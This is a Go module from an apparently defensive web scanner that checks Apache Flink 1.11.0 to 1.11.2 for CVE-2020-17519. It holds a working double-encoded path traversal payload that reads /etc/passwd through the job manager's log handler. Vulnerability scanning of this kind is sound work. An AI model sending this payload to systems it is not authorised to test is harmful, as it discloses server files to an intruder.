package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Flink{}) }

const ruleFlinkRead = "app.flink.cve-2020-17519"

// flinkRead climbs out of the job manager's log directory: the log
// handler decodes the name once more after routing, so %252f is a slash.
var flinkRead = "/jobmanager/logs/" + strings.Repeat("..%252f", 11) + "etc%252fpasswd"

// Flink checks Apache Flink's REST API for CVE-2020-17519 (1.11.0 to
// 1.11.2): the job manager's log handler reads any file the process can,
// without credentials (the REST API has none). Exploited widely.
//
// It reads /config, which names Flink and its version; where the version
// doesn't rule it out, it requests /etc/passwd through the log handler,
// the path sent as written. A passwd line is the finding. Reads only.
// Validated on 1.11.2 and 1.11.3 in test/labs/flink.
type Flink struct{}

func (Flink) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.flink",
		Name: "Apache Flink file read (CVE-2020-17519)",
		Description: "On Flink (its REST API's /config), requests /etc/passwd through the job manager's log handler " +
			"(..%252f): the file in the response means any file can be read. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "flink", "java", "traversal", "disclosure"},
		Rules:         []string{ruleFlinkRead},
	}
}

// flinkAffected is whether v is 1.11.0 to 1.11.2 (unknown versions are
// tried).
func flinkAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	lo, _ := versions.ParseVersion("1.11.0")
	hi, _ := versions.ParseVersion("1.11.2")
	return versions.Compare(pv, lo) >= 0 && versions.Compare(pv, hi) <= 0
}

func (Flink) Run(ctx context.Context, env *engine.Env) error {
	cfg, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/config"}).String())
	if err != nil || cfg.Response.StatusCode != http.StatusOK {
		return nil
	}
	var c struct {
		Version string `json:"flink-version"`
	}
	if json.Unmarshal(cfg.Body, &c) != nil || c.Version == "" {
		return nil // not Flink
	}
	if !flinkAffected(c.Version) {
		env.Note("Flink " + c.Version + " is outside CVE-2020-17519's range (1.11.0 to 1.11.2); not tried")
		return nil
	}
	req, err := rawRequest(ctx, env, http.MethodGet, flinkRead, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = flinkRead
	ev.Highlight = string(m)
	ev.Data = map[string]string{"version": c.Version, "shown": "/etc/passwd was served by the job manager's log handler"}
	env.Emit(finding.Finding{RuleID: ruleFlinkRead, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/jobmanager/logs/"}).String(), Method: http.MethodGet,
			Parameter: "log", ParameterIn: "path"},
		Evidence: ev})
	return nil
}
